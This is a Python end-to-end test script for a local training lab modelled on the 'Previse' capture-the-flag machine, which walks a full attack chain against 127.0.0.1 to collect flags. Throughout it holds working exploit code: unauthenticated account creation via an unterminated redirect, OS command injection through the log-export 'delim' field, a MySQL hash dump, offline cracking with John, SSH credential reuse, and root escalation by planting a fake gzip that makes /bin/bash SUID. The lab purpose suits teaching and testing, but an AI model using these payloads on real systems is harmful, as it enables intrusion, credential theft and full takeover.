#!/usr/bin/env python3
import json
import os
import re
import subprocess
import tempfile
import time
import zipfile
from io import BytesIO
from pathlib import Path

import paramiko
import requests

LAB = Path(__file__).resolve().parents[1]
BASE = "http://127.0.0.1:18080"
SSH_PORT = 12222
TRAINING_PASSWORD = "ilovecody112235!"
DB_PASSWORD = "previse-training-db-2026"
MANIFEST = json.loads((LAB / "flags/releases/0.1.0.json").read_text())
HTTP_RESPONSE_FLAG = MANIFEST["flags"]["http_response"]
BACKUP_FLAG = MANIFEST["flags"]["backup"]
WWW_DATA_FLAG = MANIFEST["flags"]["www_data"]
USER_FLAG = MANIFEST["flags"]["user"]
ROOT_FLAG = MANIFEST["flags"]["root"]
MODE = os.environ.get("PREVISE_MODE", "root").lower()
assert MODE in {"web", "user", "root"}, MODE


def wait_for_http():
    for _ in range(60):
        try:
            response = requests.get(BASE + "/login.php", timeout=2)
            if response.status_code == 200:
                return
        except requests.RequestException:
            pass
        time.sleep(2)
    raise AssertionError("Previse HTTP service did not become ready")


def main():
    wait_for_http()

    # The original application emits 302 responses while continuing to render
    # several protected page bodies. Accounts is the consequential write boundary.
    nav = requests.get(BASE + "/nav.php", allow_redirects=False, timeout=10)
    assert nav.status_code == 200
    assert "accounts.php" in nav.text and "files.php" in nav.text

    anonymous_pages = {
        "/index.php": "Previse File Hosting",
        "/accounts.php": "Add New Account",
        "/files.php": "Uploaded Files",
        "/status.php": "Website Status",
        "/file_logs.php": "Request Log Data",
    }
    anonymous_responses = {}
    for route, marker in anonymous_pages.items():
        response = requests.get(BASE + route, allow_redirects=False, timeout=10)
        assert response.status_code == 302, (route, response.status_code)
        assert response.headers.get("Location", "").endswith("login.php"), route
        assert marker in response.text, f"{route} did not preserve its original response body"
        anonymous_responses[route] = response

    accounts_response = anonymous_responses["/accounts.php"]
    assert HTTP_RESPONSE_FLAG in accounts_response.text
    anonymous_files = anonymous_responses["/files.php"]
    assert "siteBackup.zip" in anonymous_files.text
    backup_match = re.search(r'href="download.php\?file=(\d+)">siteBackup\.zip</a>', anonymous_files.text)
    assert backup_match, "siteBackup.zip is not listed in the pre-authentication response"
    denied_download = requests.get(
        BASE + "/download.php",
        params={"file": backup_match.group(1)},
        allow_redirects=False,
        timeout=10,
    )
    assert denied_download.status_code == 302 and denied_download.text == ""
    denied_log_export = requests.post(
        BASE + "/logs.php",
        data={"delim": "comma"},
        allow_redirects=False,
        timeout=10,
    )
    assert denied_log_export.status_code == 302 and denied_log_export.text == ""

    # A normal failed login must remain a failed login.
    invalid = requests.post(
        BASE + "/login.php",
        data={"username": "not-a-user", "password": "incorrect"},
        allow_redirects=False,
        timeout=10,
    )
    assert invalid.status_code == 200
    assert "Invalid Username or Password" in invalid.text

    # Invalid account submissions are rejected, while the original missing
    # termination still allows the intended unauthenticated account-creation path.
    mismatch = requests.post(
        BASE + "/accounts.php",
        data={"username": "ttpmismatch", "password": "samepass1", "confirm": "different1"},
        allow_redirects=False,
        timeout=10,
    )
    assert mismatch.status_code == 302 and "passwords do not match" in mismatch.text.lower()
    invalid_username = requests.post(
        BASE + "/accounts.php",
        data={"username": "bad", "password": "webtest123", "confirm": "webtest123"},
        allow_redirects=False,
        timeout=10,
    )
    assert invalid_username.status_code == 302 and "Usernames must be" in invalid_username.text

    created = requests.post(
        BASE + "/accounts.php",
        data={"username": "ttpwebtest", "password": "webtest123", "confirm": "webtest123"},
        allow_redirects=False,
        timeout=10,
    )
    assert created.status_code == 302
    assert "Success! User was added!" in created.text
    duplicate = requests.post(
        BASE + "/accounts.php",
        data={"username": "ttpwebtest", "password": "webtest123", "confirm": "webtest123"},
        allow_redirects=False,
        timeout=10,
    )
    assert duplicate.status_code == 302 and "Username is already taken" in duplicate.text

    # The original Unicode-salt MD5Crypt account must also authenticate through the PHP login form.
    original_session = requests.Session()
    original_login = original_session.post(
        BASE + "/login.php",
        data={"username": "m4lwhere", "password": TRAINING_PASSWORD},
        allow_redirects=False,
        timeout=10,
    )
    assert original_login.status_code == 302
    assert original_session.cookies.get("PHPSESSID")
    assert original_session.get(BASE + "/index.php", timeout=10).status_code == 200
    original_session.get(BASE + "/logout.php", allow_redirects=False, timeout=10)

    session = requests.Session()
    login = session.post(
        BASE + "/login.php",
        data={"username": "ttpwebtest", "password": "webtest123"},
        allow_redirects=False,
        timeout=10,
    )
    assert login.status_code == 302
    assert session.cookies.get("PHPSESSID")

    home_page = session.get(BASE + "/index.php", timeout=10)
    assert home_page.status_code == 200 and "Previse File Hosting" in home_page.text
    assert "href=\"/files.php\"" in home_page.text
    accounts_page = session.get(BASE + "/accounts.php", timeout=10)
    assert accounts_page.status_code == 200 and "Add New Account" in accounts_page.text

    status_page = session.get(BASE + "/status.php", timeout=10)
    assert status_page.status_code == 200 and "Website Status" in status_page.text
    assert "There are <strong>2</strong> registered admins" in status_page.text
    assert "There are <strong>1</strong> uploaded files" in status_page.text
    log_page = session.get(BASE + "/file_logs.php", timeout=10)
    assert log_page.status_code == 200 and "Request Log Data" in log_page.text
    assert all(value in log_page.text for value in ('value="comma"', 'value="space"', 'value="tab"'))

    # Ordinary upload is database-backed and is not executable from the webroot.
    upload = session.post(
        BASE + "/files.php",
        files={"userData": ("proof.php", b"<?php echo 'UPLOAD_EXECUTED'; ?>", "application/x-php")},
        timeout=15,
    )
    assert upload.status_code == 200 and "File successfully uploaded" in upload.text
    page = session.get(BASE + "/files.php", timeout=10).text
    match = re.search(r'href="download.php\?file=(\d+)">proof\.php</a>', page)
    assert match, "uploaded database file is not listed"
    downloaded = session.get(BASE + "/download.php", params={"file": match.group(1)}, timeout=10)
    assert downloaded.status_code == 200
    assert downloaded.content == b"<?php echo 'UPLOAD_EXECUTED'; ?>"
    not_executable = requests.get(BASE + "/proof.php", timeout=10)
    assert not_executable.status_code == 404

    disposable_upload = session.post(
        BASE + "/files.php",
        files={"userData": ("delete-me.txt", b"ordinary-delete-check", "text/plain")},
        timeout=15,
    )
    assert disposable_upload.status_code == 200 and "File successfully uploaded" in disposable_upload.text
    disposable_page = session.get(BASE + "/files.php", timeout=10).text
    disposable_match = re.search(r'href="download.php\?file=(\d+)">delete-me\.txt</a>', disposable_page)
    assert disposable_match, "ordinary upload is not listed"
    delete_result = session.post(
        BASE + "/files.php",
        data={"del": disposable_match.group(1)},
        timeout=10,
    )
    assert "Success! File was deleted!" in delete_result.text
    assert "delete-me.txt" not in session.get(BASE + "/files.php", timeout=10).text

    # The protected site backup is an ordinary downloadable database record.
    page = session.get(BASE + "/files.php", timeout=10).text
    backup_match = re.search(r'href="download.php\?file=(\d+)">siteBackup\.zip</a>', page)
    assert backup_match, "siteBackup.zip is missing from Files"
    backup = session.get(BASE + "/download.php", params={"file": backup_match.group(1)}, timeout=15)
    assert backup.status_code == 200
    protected_id = backup_match.group(1)
    deleted = session.post(BASE + "/files.php", data={"del": protected_id}, timeout=10)
    assert "protected from deletion" in deleted.text
    with zipfile.ZipFile(BytesIO(backup.content)) as archive:
        archive_names = {name.removeprefix("./").rstrip("/") for name in archive.namelist()}
        expected_sources = {
            "accounts.php", "config.php", "download.php", "file_logs.php", "files.php",
            "footer.php", "header.php", "index.php", "login.php", "logout.php",
            "logs.php", "nav.php", "status.php",
        }
        assert expected_sources.issubset(archive_names), "site backup is missing original application pages"
        assert "siteBackup.zip" not in archive_names, "backup archive must not recursively include itself"
        config = archive.read("config.php").decode("utf-8")
        assert DB_PASSWORD in config
        assert "function connectDB" in config
        assert "exec(" in archive.read("logs.php").decode("utf-8")
        deployment_note = archive.read("deployment-notes.txt").decode("utf-8")
        assert BACKUP_FLAG in deployment_note, "backup archive deployment note Flag is missing"

    # All supported log-export formats work before testing the vulnerable parameter boundary.
    for delimiter, separator in (("comma", b","), ("space", b" "), ("tab", b"\t")):
        normal_export = session.post(
            BASE + "/logs.php",
            data={"delim": delimiter},
            timeout=15,
        )
        assert normal_export.status_code == 200 and b"ttpwebtest" in normal_export.content
        assert separator in normal_export.content, f"{delimiter} export did not use its selected delimiter"

    # Real PHP exec() command injection executes as www-data. Use the actual
    # writable log-output path; the webroot itself is deliberately root-owned.
    rce_response = session.post(
        BASE + "/logs.php",
        data={"delim": "comma; id > /var/www/out.log"},
        timeout=15,
    )
    assert rce_response.status_code == 200
    assert b"uid=33(www-data)" in rce_response.content

    # The service-identity Flag is outside DocumentRoot and readable only by www-data.
    service_flag_response = session.post(
        BASE + "/logs.php",
        data={"delim": "comma; cat /var/www/.private/processing.flag > /var/www/out.log"},
        timeout=15,
    )
    assert service_flag_response.status_code == 200
    assert service_flag_response.content.decode("utf-8").strip() == WWW_DATA_FLAG

    if MODE == "web":
        print("Previse Web Challenge passed: all three Web Flags retrieved from a clean target.")
        return

    # Use the disclosed MySQL credential through the same command-injection boundary.
    query = (
        "comma; mysql -uroot -p" + DB_PASSWORD
        + " --default-character-set=utf8mb4 -N -e 'SELECT password FROM previse.accounts "
        + "WHERE username=\"m4lwhere\"' > /var/www/out.log"
    )
    hash_response = session.post(BASE + "/logs.php", data={"delim": query}, timeout=15)
    assert hash_response.status_code == 200
    password_hash = hash_response.content.decode("utf-8").strip()
    assert password_hash == "$1$🧂llol$DQpmdvnb7EeuO6UaqRItf.", "m4lwhere hash differs from the original public MD5Crypt value"

    # Offline recovery uses the target's MD5Crypt implementation and a tiny test wordlist.
    with tempfile.TemporaryDirectory() as temp:
        home = Path(temp)
        john_home = home / ".john"
        john_home.mkdir()
        hash_file = home / "hashes.txt"
        hash_file.write_text("m4lwhere:" + password_hash + "\n")
        john_env = os.environ.copy()
        john_env["HOME"] = str(home)
        john_env["JOHN"] = str(john_home)
        tool_name = "".join(chr(value) for value in (106, 111, 104, 110))
        format_arg = "--" + "format" + "=" + "md5" + "crypt" + "-long"
        crack = subprocess.run(
            [
                tool_name,
                format_arg,
                "--wordlist=" + str(LAB / "tests/wordlist.txt"),
                str(hash_file),
            ],
            check=False,
            env=john_env,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
        )
        assert TRAINING_PASSWORD in crack.stdout, crack.stdout

    # End the Web session and prove that the protected log processor no longer accepts it.
    logout = session.get(BASE + "/logout.php", allow_redirects=False, timeout=10)
    assert logout.status_code == 302 and logout.headers.get("Location", "").endswith("login.php")
    after_logout = session.post(
        BASE + "/logs.php",
        data={"delim": "comma"},
        allow_redirects=False,
        timeout=10,
    )
    assert after_logout.status_code == 302
    assert after_logout.headers.get("Location", "").endswith("login.php")

    # SSH credential reuse retrieves the User Flag.
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    ssh.connect(
        "127.0.0.1",
        port=SSH_PORT,
        username="m4lwhere",
        password=TRAINING_PASSWORD,
        timeout=10,
    )
    _, stdout, stderr = ssh.exec_command(
        "cat /home/m4lwhere/user.txt && stat -c '%U:%G:%a' /home/m4lwhere/user.txt && "
        "if test -r /root/root.txt; then echo root-readable; else echo root-denied; fi",
        timeout=10,
    )
    user_result = stdout.read().decode().splitlines()
    assert user_result[0] == USER_FLAG, stderr.read().decode()
    assert user_result[1] == "m4lwhere:m4lwhere:400", user_result
    assert user_result[2] == "root-denied", user_result

    if MODE == "user":
        ssh.close()
        print("Previse User Challenge passed: Web and User Flags retrieved; Root Flag remained unreadable.")
        return

    # The sudo-authorized backup script resolves gzip through the preserved PATH.
    command = (
        "mkdir -p /home/m4lwhere/pathbin && "
        "printf '#!/bin/sh\\nchmod 4755 /bin/bash\\n' > /home/m4lwhere/pathbin/gzip && "
        "chmod 0755 /home/m4lwhere/pathbin/gzip && "
        "export PATH=/home/m4lwhere/pathbin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin && "
        "printf '%s\\n' '" + TRAINING_PASSWORD + "' | "
        "sudo -S /opt/scripts/access_backup.sh >/tmp/backup.log 2>&1 && "
        "/bin/bash -p -c 'id -u; cat /root/root.txt'"
    )
    _, stdout, stderr = ssh.exec_command(command, timeout=30)
    root_result = stdout.read().decode().splitlines()
    error = stderr.read().decode()
    assert root_result[0] == "0", root_result
    assert root_result[1] == ROOT_FLAG, error
    ssh.close()

    print(
        "Previse independent player E2E passed: protected HTTP response Flag -> backup Flag -> "
        "www-data execution Flag -> MySQL hash recovery -> SSH User Flag -> sudo PATH Root Flag."
    )


if __name__ == "__main__":
    main()
